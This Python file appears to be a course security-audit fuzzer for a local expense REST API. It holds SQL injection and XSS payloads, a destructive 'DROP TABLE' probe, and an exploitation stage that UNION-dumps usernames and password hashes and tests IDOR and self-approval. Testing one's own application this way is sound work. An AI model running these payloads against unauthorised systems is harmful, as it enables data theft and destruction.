#this file contains an automated REST API Fuzzer tool
#it executes a security audit against any target API in 7 stages:
# 1. route discovery & dynamic schema inference
# 2. user provisioning
# 3. authentication and JWT integrity verification
# 4. SQL injection and XSS payload fuzzing
# 5. extreme input testing
# 6. role-based access control matrix
# 7. active exploitation verification against discovered /api/vuln/* routes

import argparse 
import sys 
import uuid
import requests

#parse command-line arguments specifying the target REST API host and TCP port
def parse_args():
    parser = argparse.ArgumentParser(
        description="ITC 4247 Automated REST API Security Fuzzer & Exploiter"
    )
    parser.add_argument(
        #CLI flags for target web host
        "-w",
        "--host", 
        default="127.0.0.1", #default to local Docker API address
        help="Target host IP/domain (default: 127.0.0.1)",
    )
    parser.add_argument(
        #CLI flags for target TCP ports
        "-p",
        "--port",
        type=int, #integer parsing for TCP port number
        default=8080, #default to API's exposed port in docker-compose.yaml
        help="Target port (default: 8080)",
    )
    return parser.parse_args()

#core class that captures session  state, discovered schemas, test suites and audit reporting
class SecurityFuzzer:
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip("/") #removes trailing slash from target base URL to avoid //api/...
        self.session = requests.Session() #creates HTTP session using the requests library 
        self.results = [] #initializes an empty list that will store audit outcomes
        #empty dictionaries that will hold the available API endpoints (paths) and data models (schemas) used to build valid test payloads
        self.paths = {}
        self.schemas = {}
        #holds the valid baseline JSON payload that represents an expense
        #used when testing POST /api/expenses
        self.expense_schema_sample = {}
        #defaults to 1 as a fallback
        #designed to store ID of an expense that will be used to check for authorization vulnerabilities like IDOR or RBAC bypasses
        self.created_expense_id = 1 

    #standarizes how every test is logged and displayed
    def record(self, category: str, test_name: str, passed: bool, detail: str):
        status = "PASS" if passed else "FAIL" #converts boolean flag to string
        self.results.append((category, test_name, status, detail))
        print(f"[{status}] {category:<15} | {test_name:<38} | {detail}")

    #-------------------------------------------------------------
    # Stage 1: OpenAPI route discovery & dynamic schema inferencege
    def discover_openapi(self) -> bool:
        try:
            r = self.session.get(f"{self.base_url}/openapi.json", timeout=5) #sends GET request to /openapi.json to fetch specifications
            if r.status_code != 200:
                self.record("Discovery", "Fetch OpenAPI Spec", False, f"HTTP {r.status_code}") #Log failure
                return False

            spec = r.json()
            self.paths = spec.get("paths", {}) #extracts the paths dictionary form thr JSON
            total_ops = sum(len(methods) for methods in self.paths.values()) #counts the total number of HTTP operations in all paths
            self.schemas = spec.get("components", {}).get("schemas", {}) #extracts data model definitions so the test will know what fields and types each endpoint expects
            self._build_sample_expense_payload()

            #logs the discovery results
            #marks the test as PASS if at least 8 API operations were ok
            self.record(
                "Discovery",
                "Enumerate OpenAPI Routes",
                total_ops >= 8,
                f"Found {total_ops} operations across {len(self.paths)} paths",
            )
            return True 

        #network error handling
        except requests.RequestException as exc:
            self.record("Discovery", "Target Reachability", False, str(exc)) #logs FAIL details
            return False

    #searches the parsed schemas and locates requests/input data model that matche a set of keywords
    #filters out output/response models
    #returns the macthing schema dictionary or empty disctionary if nothing matches
    def _find_schema(self, keywords: tuple[str, ...]) -> dict:
        for name, schema in self.schemas.items(): #loops over every schema name and its definition
            lower_name = name.lower()
            if (
                any(k in lower_name for k in keywords) #checks if at least one target keyword appears in the schema
                #excludes read-only response schemas
                and "response" not in lower_name
                and "out" not in lower_name
            ):
                return schema
        return {} 

    #builds a valid JSON payload
    #it inspects the target API schema properties and ensures that POST tests send realistic data without hardcoding field names
    def _build_sample_expense_payload(self):
        create_schema = self._find_schema(("expensecreate", "expensein", "expense")) #calls the _find_schema function in order to find the input mofel based on the keywords
        props = create_schema.get("properties", {}) #extracts the properties dictionary

        sample = {}
        for field_name, meta in props.items():
            #inspects each property in the expensecreate schema, reads the JSON type
            #filters out null and picks the primary type
            #if none is found it defaults to string
            field_type = meta.get("type", "string")
            if "anyOf" in meta:
                types = [item.get("type") for item in meta["anyOf"] if item.get("type") != "null"]
                field_type = types[0] if types else "string"

            #populates each field with a safe baseline value that matches its sematic type
            if field_name in ("amount", "price", "cost", "total") or field_type in ("number", "integer"):
                sample[field_name] = 45.50
            elif "date" in field_name:
                sample[field_name] = "2026-12-01"
            else:
                sample[field_name] = "Security Audit Test Item"

        #fallback payload if the schema does not have expense properties
        if not sample:
            sample = {"title": "Security Audit Test Item", "amount": 45.50, "category": "Travel"}
        self.expense_schema_sample = sample

    #---------------------------------------------------------
    #Stage 2: user provisioning
    def register_and_login(self, role: str = "employee") -> tuple[str, str, str]:
        #generates random unique credentials
        suffix = uuid.uuid4().hex[:8]
        username = f"fuzz_{role}_{suffix}"
        email = f"{username}@example.com"
        password = "StrongPassword123!"

        #searches self.schemas for the registartion input model 
        #if a schema is found it maps the field names
        #else it uses a default dictionary 
        reg_schema = self._find_schema(("usercreate", "register", "signup", "userin"))
        reg_props = reg_schema.get("properties", {})
        if reg_props:
            reg_payload = {}
            for k in reg_props:
                if "email" in k:
                    reg_payload[k] = email
                elif "pass" in k:
                    reg_payload[k] = password
                elif "role" in k:
                    reg_payload[k] = role
                else:
                    reg_payload[k] = username
        else:
            reg_payload = {
                "username": username,
                "email": email,
                "password": password,
                "role": role,
            }

        #sends POST /api/auth/register with the constructed JSON body
        self.session.post(f"{self.base_url}/api/auth/register", json=reg_payload, timeout=5)


        #builds the login payload based on the UserLogin schema
        login_schema = self._find_schema(("userlogin", "login", "tokenrequest"))
        login_props = login_schema.get("properties", {})
        if login_props:
            login_payload = {}
            for k in login_props:
                if "email" in k:
                    login_payload[k] = email
                elif "pass" in k:
                    login_payload[k] = password
                else:
                    login_payload[k] = username
        else:
            login_payload = {"username": username, "password": password}

        #authenticates against POST /api/auth/login to retrieve a live bearer JWT
        login_resp = self.session.post(
            f"{self.base_url}/api/auth/login", json=login_payload, timeout=5
        )
        if login_resp.status_code != 200: #returns empty token if login failed
            return username, email, ""

        #extracts token and returns it along with the credentials
        token = login_resp.json().get("access_token", "") 
        return username, email, token

    #-----------------------------------------------------
    #Stage 3: authentication and JWT integrity verification
    def test_auth_and_jwt(self, valid_token: str):
        #checks unauthenticated request
        r_no_auth = self.session.get(f"{self.base_url}/api/expenses", timeout=5) #skip authorization header
        self.record(
            "Auth / JWT",
            "Reject Unauthenticated GET /api/expenses",
            r_no_auth.status_code in (401, 403),
            f"HTTP {r_no_auth.status_code}",
        )

        #tampers the last 4 characters to of the valid JWT signature to test signature verification
        tampered = valid_token[:-4] + "dead" if len(valid_token) > 10 else "invalid.jwt.token" #changes the last 4 characters to "dead"
        r_tamper = self.session.get(
            f"{self.base_url}/api/users/me",
            headers={"Authorization": f"Bearer {tampered}"},
            timeout=5,
        )
        self.record(
            "Auth / JWT",
            "Reject Tampered JWT Signature",
            r_tamper.status_code in (401, 403), 
            #if it accepts and doesnt return 401 or 403 
            #then it means that the server is decoding JWT payloads without verifying signatures
            f"HTTP {r_tamper.status_code}",
        )

        #sends a non-JWT malformed string as a token to verify error handling 
        r_malformed = self.session.get(
            f"{self.base_url}/api/users/me",
            headers={"Authorization": "Bearer not-a-valid-jwt"},
            timeout=5,
        )
        self.record(
            "Auth / JWT",
            "Reject Malformed Bearer Token",
            r_malformed.status_code in (401, 403),
            f"HTTP {r_malformed.status_code}",
        )

    #-----------------------------------------------------
    #Stage 4: SQL injection and XSS payload fuzzing
    
    def test_sqli_and_xss(self, token: str):
        headers = {"Authorization": f"Bearer {token}"}
        sqli_payloads = [ 
            "' OR '1'='1' --", #tries to bypass login checks where input is concatenated directly into a WHERE clause
            "admin' UNION SELECT 1,2,3,4,5 --", #tries to append arbitrary query columns to extract data
            "1; DROP TABLE expenses; --", #checks if stacked queries are permitted by the database driver
        ]
        xss_payloads = [ #checks how the API handles raw HTML and JS characters during JSON parsing and persistence
            "<script>alert(1)</script>",
            "\"><img src=x onerror=alert(document.cookie)>",
        ]

        #login SQL injection check
        sqli_safe = True
        last_code = 0
        for payload in sqli_payloads:
            r = self.session.post(
                f"{self.base_url}/api/auth/login", #public login endpoint
                json={"username": payload, "email": payload, "password": "' OR 1=1 --"}, 
                timeout=5,
            )
            last_code = r.status_code #checks response status
            if r.status_code == 200 or r.status_code >= 500: 
            #200: is an authentication bypass, the query returned a valid user record and issued a token
            #500: is an unhandled database error
                sqli_safe = False 
                break

        self.record(
            "SQL Injection",
            "Login Auth Bypass & 500 Crash Check",
            sqli_safe, #PASS only when all SQL injection attempts are blocked
            f"Blocked safely (HTTP {last_code})",
        )

        #injecting SQL and XSS payloads into all the string fields of POST /api/expenses to verify crash resilience
        text_keys = [k for k, v in self.expense_schema_sample.items() if isinstance(v, str)] #identifying the text fields
        inj_safe = True
        for payload in sqli_payloads + xss_payloads:
            fuzzed_body = dict(self.expense_schema_sample) #clones baseline valid payload
            for k in text_keys:
                fuzzed_body[k] = payload

            r = self.session.post(
                f"{self.base_url}/api/expenses",
                headers=headers,
                json=fuzzed_body,
                timeout=5,
            )
            if r.status_code >= 500:
                inj_safe = False
                break

        self.record(
            "Input Fuzzing",
            "SQLi/XSS Payloads in Expense Body",
            inj_safe,
            "No 500 server crashes (ORM parameterized)",
        )

    #----------------------------------------------------
    #Stage 5: Extreme input testing
    def test_boundary_and_types(self, token: str):
        headers = {"Authorization": f"Bearer {token}"}
        numeric_keys = [ #identifing the numeric fields
            k for k, v in self.expense_schema_sample.items() if isinstance(v, (int, float))
        ]
        text_keys = [k for k, v in self.expense_schema_sample.items() if isinstance(v, str)] #identifying the text fields

        #testing if negative nmbers will be rejected
        if numeric_keys:
            neg_body = dict(self.expense_schema_sample)
            neg_body[numeric_keys[0]] = -500.00
            r_neg = self.session.post(
                f"{self.base_url}/api/expenses", headers=headers, json=neg_body, timeout=5
            )
            self.record(
                "Validation",
                "Reject Negative Numeric Amount",
                r_neg.status_code == 422,
                f"HTTP {r_neg.status_code}",
            )

            #checking wrong input - putting a string where a float is expected
            type_body = dict(self.expense_schema_sample)
            type_body[numeric_keys[0]] = "not_a_number"
            r_type = self.session.post(
                f"{self.base_url}/api/expenses", headers=headers, json=type_body, timeout=5
            )
            self.record(
                "Validation",
                "Reject Type Confusion (String->Float)",
                r_type.status_code == 422,
                f"HTTP {r_type.status_code}",
            )

        #long text check- putting very large text size in input fields
        if text_keys:
            long_body = dict(self.expense_schema_sample)
            long_body[text_keys[0]] = "A" * 10000 #10k characters input
            r_long = self.session.post(
                f"{self.base_url}/api/expenses", headers=headers, json=long_body, timeout=5
            )
            self.record(
                "Validation",
                "Reject Oversized String (10,000 chars)",
                r_long.status_code == 422,
                f"HTTP {r_long.status_code}",
            )

    #--------------------------------------------------------
    #Step 6: role-based access control matrix
    def test_idor_and_rbac(self, emp_a_token: str, emp_b_token: str, mgr_token: str):
        headers_a = {"Authorization": f"Bearer {emp_a_token}"} #victim employee a credentials
        headers_b = {"Authorization": f"Bearer {emp_b_token}"} #victim employee b credentials
        headers_mgr = {"Authorization": f"Bearer {mgr_token}"} #legitimate manager credentials 

        #employee a creates a legitimate expense record to serve as the authentication test target
        create_r = self.session.post(
            f"{self.base_url}/api/expenses", #sends POST request to /api/expenses authenticated as employee a
            headers=headers_a,
            json=self.expense_schema_sample,
            timeout=5,
        )

        #Insecure Direct Object Reference (IDOR) test
        #checks whether the expense was created 
        if create_r.status_code not in (200, 201):
            self.record(
                "Setup",
                "Create Baseline Expense for IDOR Test",
                False,
                f"HTTP {create_r.status_code}: {create_r.text[:80]}",
            )
            return

        #parses the JSON response from POST /api/expenses and extracts a new id
        #if the id is missing it defaults to 1
        expense_id = create_r.json().get("id", 1)
        self.created_expense_id = expense_id

        #sends a GET request to retrieve employees a expenses
        #however it authenticates using employee b header
        #if the test fails it means that the backend doesnt verify id ownership but just sees if the user is logged in
        r_idor_get = self.session.get(
            f"{self.base_url}/api/expenses/{expense_id}", headers=headers_b, timeout=5
        )
        self.record(
            "IDOR / RBAC",
            f"Block Cross-Employee GET /expenses/{expense_id}",
            r_idor_get.status_code in (403, 404),
            f"HTTP {r_idor_get.status_code}",
        )

        #testing if employee b can delete employees a id by sending a DELETE request
        r_idor_del = self.session.delete(
            f"{self.base_url}/api/expenses/{expense_id}", headers=headers_b, timeout=5
        )
        self.record(
            "IDOR / RBAC",
            f"Block Cross-Employee DELETE /expenses/{expense_id}",
            r_idor_del.status_code in (403, 404),
            f"HTTP {r_idor_del.status_code}",
        )

        #vertical privilege escalation check
        #testing if employee a can request a change of status by sending a PATCH request
        r_emp_patch = self.session.patch(
            f"{self.base_url}/api/expenses/{expense_id}/status",
            headers=headers_a,
            json={"status": "approved"},
            timeout=5,
        )
        #the test is marked as PASS if the server authenticates the user but denied the action due to insufficient role privileges
        self.record(
            "IDOR / RBAC",
            "Block Employee Status Approval (RBAC)",
            r_emp_patch.status_code == 403,
            f"HTTP {r_emp_patch.status_code}",
        )

        #testing if the manager's request will be approved, by testing 3 different parameters
        #it tries to match how the backend is written so that it accepts the request
        if mgr_token:
            #sends status=approved in lowercase, in the body
            #if the server returns 200OK then the 2 other ifs are not executed
            r_mgr_patch = self.session.patch(
                f"{self.base_url}/api/expenses/{expense_id}/status",
                headers=headers_mgr,
                json={"status": "approved"},
                timeout=5,
            )
            #if the previous attempt failed it tries to send
            #a url query parameter: /api/expenses/1/status?status=approved
            #instead of putting the data in the body it puts it in the URL
            if r_mgr_patch.status_code == 422:
                r_mgr_patch = self.session.patch(
                    f"{self.base_url}/api/expenses/{expense_id}/status",
                    headers=headers_mgr,
                    params={"status": "approved"},
                    timeout=5,
                )
            #if the URL query also fails then it tries approved in the body again but written in uppercase
            if r_mgr_patch.status_code == 422:
                r_mgr_patch = self.session.patch(
                    f"{self.base_url}/api/expenses/{expense_id}/status",
                    headers=headers_mgr,
                    json={"status": "APPROVED"},
                    timeout=5,
                )
            #recording the final outcome
            #if code=200 then the manager successfully approved the expense 
            #else the manager was blocked
            self.record(
                "IDOR / RBAC",
                "Allow Manager Status Approval (RBAC)",
                r_mgr_patch.status_code == 200,
                f"HTTP {r_mgr_patch.status_code}",
            )

    #--------------------------------------
    #Step 7: active exploitation verification against discovered /api/vuln/* routes
    # goal is to prove end to end exploitability with zero false positives
    def exploit_discovered_vulns(self, emp_b_token: str):
        #scans self.paths for any route that may contain /vuln/
        #if there are none then it exits
        vuln_paths = [p for p in self.paths if "/vuln/" in p]
        if not vuln_paths:
            return

        print("\n=== Active Exploitation Module (/api/vuln/* Targets Discovered) ===\n")
        headers_b = {"Authorization": f"Bearer {emp_b_token}"}

        #Exploit UNION-based SQL Injection to enumerate schema & dump users table
        if "/api/vuln/expenses/search" in self.paths:
            # Step 1a: Discover exact column names of the 'users' table via information_schema
            col_probe = (
                "' UNION SELECT '0', column_name, table_name, 'schema' "
                "FROM information_schema.columns WHERE table_name='users' -- "
            )
            pwd_col = "hashed_password"
            try:
                r_cols = self.session.get(
                    f"{self.base_url}/api/vuln/expenses/search",
                    params={"q": col_probe},
                    timeout=5,
                )
                if r_cols.status_code == 200:
                    cols = [row.get("col1", "") for row in r_cols.json()]
                    for c in cols:
                        if "pass" in c.lower():
                            pwd_col = c
                            break
            except requests.RequestException:
                pass

            # Step 1b: Dump usernames, password hashes, and roles from users table
            extracted_row = None
            sqli_union = f"' UNION SELECT CAST(id AS CHAR), username, {pwd_col}, role FROM users -- "
            try:
                r_sqli = self.session.get(
                    f"{self.base_url}/api/vuln/expenses/search",
                    params={"q": sqli_union},
                    timeout=5,
                )
                if r_sqli.status_code == 200:
                    for row in r_sqli.json():
                        if str(row.get("col2", "")).startswith("$2"):
                            extracted_row = row
                            break
            except requests.RequestException:
                pass

            if extracted_row:
                self.record(
                    "EXPLOIT [SQLi]",
                    "UNION Dump of Users & Password Hashes",
                    False,
                    f"VULNERABLE! Extracted user={extracted_row.get('col1')} ({pwd_col}={str(extracted_row.get('col2'))[:16]}...)",
                )
            else:
                self.record("EXPLOIT [SQLi]", "UNION Dump of Users Table", True, "Not exploitable")

        # 2. Exploit IDOR to read Employee A's private expense using Employee B's token
        if "/api/vuln/expenses/{expense_id}" in self.paths:
            target_id = self.created_expense_id
            try:
                r_idor = self.session.get(
                    f"{self.base_url}/api/vuln/expenses/{target_id}",
                    headers=headers_b,
                    timeout=5,
                )
                if r_idor.status_code == 200:
                    self.record(
                        "EXPLOIT [IDOR]",
                        f"Cross-User Data Theft GET /vuln/expenses/{target_id}",
                        False,
                        f"VULNERABLE! Employee B stole record: {str(r_idor.json())[:55]}...",
                    )
                else:
                    self.record("EXPLOIT [IDOR]", "Cross-User Data Theft", True, "Blocked")
            except requests.RequestException as exc:
                self.record("EXPLOIT [IDOR]", "Cross-User Data Theft", False, f"Server crash: {exc}")

        # 3. Exploit Broken RBAC to self-approve expense as a standard employee
        if "/api/vuln/expenses/{expense_id}/approve" in self.paths:
            target_id = self.created_expense_id
            try:
                r_priv = self.session.patch(
                    f"{self.base_url}/api/vuln/expenses/{target_id}/approve",
                    headers=headers_b,
                    timeout=5,
                )
                if r_priv.status_code == 200:
                    self.record(
                        "EXPLOIT [RBAC]",
                        "Privilege Escalation: Employee Self-Approval",
                        False,
                        f"VULNERABLE! Status forced to '{r_priv.json().get('status')}' by non-manager",
                    )
                else:
                    self.record("EXPLOIT [RBAC]", "Employee Self-Approval", True, "Blocked")
            except requests.RequestException as exc:
                self.record("EXPLOIT [RBAC]", "Employee Self-Approval", False, f"Server crash: {exc}")

    def run(self):
        print(f"\n=== ITC 4247 Security Fuzzer & RBAC Audit ({self.base_url}) ===\n")
        if not self.discover_openapi():
            sys.exit(1)

        _, _, token_emp_a = self.register_and_login("employee")
        _, _, token_emp_b = self.register_and_login("employee")
        _, _, token_mgr = self.register_and_login("manager")

        if not token_emp_a or not token_emp_b:
            self.record(
                "Setup",
                "Register & Authenticate Test Users",
                False,
                "Could not obtain JWT tokens from /api/auth/login",
            )
            sys.exit(1)

        self.test_auth_and_jwt(token_emp_a)
        self.test_sqli_and_xss(token_emp_a)
        self.test_boundary_and_types(token_emp_a)
        self.test_idor_and_rbac(token_emp_a, token_emp_b, token_mgr)
        self.exploit_discovered_vulns(token_emp_b)

        passed = sum(1 for r in self.results if r[2] == "PASS")
        total = len(self.results)
        print(f"\n=== Audit Complete: {passed}/{total} security checks passed ===\n")
        if passed < total:
            sys.exit(1)


if __name__ == "__main__":
    args = parse_args()
    target_url = f"http://{args.host}:{args.port}"
    SecurityFuzzer(target_url).run()
